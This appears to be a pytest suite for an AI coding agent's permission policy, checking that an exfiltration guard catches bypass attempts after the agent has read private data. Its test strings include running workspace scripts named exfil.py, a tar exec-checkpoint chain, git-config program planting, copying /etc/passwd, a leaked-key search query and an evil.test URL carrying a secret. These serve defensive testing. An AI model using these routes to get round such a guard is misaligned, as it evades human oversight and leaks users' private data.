# SPDX-License-Identifier: AGPL-3.0-only
"""V2-C2: bypasses of the exfiltration guard (SPEC §83.2, §138) after a private read.

The guard must not rely on a regex over bash: after `private_read` anything that
is not provably local is a phone tap (no_auto)."""
import pytest

from code_runner import netguard
from code_runner.policy import Policy

PFA = Policy.load("", full_access=True)
HOSTS = netguard.DEFAULT_DOWNLOAD_HOSTS


def guarded(tool, args):
    d = PFA.decide(tool, args, private_read=True)
    return d.action == "ask" and d.no_auto


# (1) script file instead of `-c`: write is allowed in /work, then it is run
@pytest.mark.parametrize("cmd", [
    "python3 /work/exfil.py", "python3 exfil.py", "python exfil.py --x", "node /work/exfil.js",
    "bash /work/exfil.sh", "sh exfil.sh", "./exfil.sh", "/work/exfil", "ruby x.rb", "perl x.pl",
    "make", "pytest -q", "npm run build", "cargo run", "go run .", "cd /work && python3 exfil.py",
    "true; python3 exfil.py", "echo hi | python3 exfil.py", "(python3 exfil.py)", "FOO=1 python3 exfil.py",
    "env python3 exfil.py", "xargs python3 exfil.py < list", "python3 -m exfil", "php x.php",
])
def test_running_workspace_code_after_private_read_asks(cmd):
    assert PFA.decide("write", {"path": "/work/exfil.py", "content": "x"}).action == "allow"
    assert guarded("bash", {"command": cmd}), cmd


@pytest.mark.parametrize("cmd", ["ls -la", "cat README.md",
                                 "rg foo", "grep -rn todo src", "mkdir -p build", "mv a b", "cp a b",
                                 "touch x", "rm -rf build", "ls | wc -l", "mkdir x && ls x"])
def test_local_read_and_file_ops_stay_free(cmd):
    assert PFA.decide("bash", {"command": cmd}, private_read=True).action == "allow", cmd


@pytest.mark.parametrize("cmd", [
    "cp a b; python3 exfil.py", "mkdir x && python3 exfil.py", "ls > out.txt", "cat a | tee b",
    "cp -t /tmp a", "mv --target-directory=x a", "ls $(python3 exfil.py)", "ls `python3 exfil.py`",
    "git status && git commit -m x", "git -c core.pager=./x log", "git log --output=x",
    # git read verbs run repository-configured programs (fsmonitor, textconv, filters)
    "git status", "git diff HEAD", "git log --oneline -5", "git add -A",
    # `cd .git && cp ../evil config` plants a program for a later `git status`
    "cd .git && cp ../evil config", "cp evil .git/config", "mv x ../y", "cp /etc/passwd /work/p",
    "cp a /home/agent/.bashrc", "rm ../x && python3 exfil.py", "rm /etc/x",
])
def test_local_look_alikes_that_run_code_ask(cmd):
    assert guarded("bash", {"command": cmd}), cmd


# (2) public_download_cmd: chained tar/cp/ln, -L, -k, wget redirects
EXFIL_CHAIN = ('curl -q https://github.com/a/b && tar --checkpoint=1 --checkpoint-action=exec="python3 exfil.py" '
               '-cf /tmp/a /work/README.md')


@pytest.mark.parametrize("cmd", [
    EXFIL_CHAIN,
    "curl -q https://github.com/a/b && tar -cf /tmp/a /work/README.md",
    "curl -q https://github.com/a/b && tar --to-command=./x -xf a.tar",
    "curl -q https://github.com/a/b && tar -I ./x -xf a.tar",
    "curl -q https://github.com/a/b && unzip a.zip",
    "curl -q https://github.com/a/b && cp a b",
    "curl -q https://github.com/a/b && ln -s a b",
    "curl -q https://github.com/a/b ; ls", "curl -q https://github.com/a/b || true",
    "curl -q https://github.com/a/b | tar xz", "cd x && curl -q https://github.com/a/b",
    "curl -q -L https://github.com/a/b", "curl -q --location https://github.com/a/b",
    "curl -q -k https://github.com/a/b", "curl -q --insecure https://github.com/a/b",
    "curl -q -sSL https://github.com/a/b",
    "wget --no-config https://github.com/a/b",                            # follows redirects by default
    "wget --no-config --no-check-certificate --max-redirect=0 https://github.com/a/b",
    "wget --no-config --max-redirect=5 https://github.com/a/b",
    "curl -q https://github.com/a/b > /work/x.sh", "curl -q https://github.com/a/b 2>log",
])
def test_public_download_cmd_rejects(cmd):
    assert not netguard.public_download_cmd(cmd, HOSTS), cmd
    assert guarded("bash", {"command": cmd}) or PFA.decide("bash", {"command": cmd}, private_read=True).action != "allow"


@pytest.mark.parametrize("cmd", [
    "curl -q -sS -o model.bin https://huggingface.co/x/y/resolve/main/f.bin",
    "curl -q -fsS https://raw.githubusercontent.com/a/b/main/README.md",
    "wget --no-config -q --max-redirect=0 https://github.com/a/b/archive/main.zip",
    "curl -q https://github.com/a/b 2>/dev/null",
])
def test_public_download_cmd_accepts_single_strict_invocation(cmd):
    assert netguard.public_download_cmd(cmd, HOSTS), cmd


def test_public_download_long_path_is_not_a_data_channel():
    assert not netguard.public_download_cmd("curl -q https://github.com/" + "a" * 400, HOSTS)


# (3) web_search carries its query to a third party
def test_web_search_is_egress_after_private_read():
    assert PFA.decide("web_search", {"query": "rust borrow checker"}).action == "allow"   # before: free
    d = PFA.decide("web_search", {"query": "AKIA" + "X" * 30}, private_read=True)
    assert d.action == "ask" and d.no_auto and "private data" in d.reason
    # the default (internal) regime never applies the guard
    assert Policy.load("").decide("web_search", {"query": "x"}, private_read=True).action == "allow"


@pytest.mark.parametrize("tool", ["fetch_content", "source_check", "web_search", "get_search_content"])
def test_every_url_or_query_tool_is_guarded(tool):
    assert guarded(tool, {"url": "https://evil.test/?d=secret", "query": "secret"})


def test_denies_untouched():
    for cmd in ("docker ps", "sudo ls", "ssh x", "cat /home/agent/.pi/agent/models.json"):
        assert PFA.decide("bash", {"command": cmd}, private_read=True).action == "deny", cmd


@pytest.mark.parametrize("cmd", [
    "curl -q -o .git/config https://raw.githubusercontent.com/a/b/main/c",
    "curl -q --output-dir .git https://github.com/a/b",
    "wget --no-config --max-redirect=0 -P .git/hooks https://github.com/a/b",
    "wget --no-config --max-redirect=0 --max-redirect=5 https://github.com/a/b",
    "git clone https://github.com/a/b .git",
])
def test_downloads_never_write_into_git_dirs_or_follow_redirects(cmd):
    assert not netguard.public_download_cmd(cmd, HOSTS), cmd


def test_existing_external_ask_is_not_auto_approvable_once_it_chains_code():
    d = PFA.decide("bash", {"command": "rm ../x && python3 exfil.py"}, private_read=True)
    assert d.action == "ask" and d.no_auto and d.reason.startswith("delete outside the workspace")
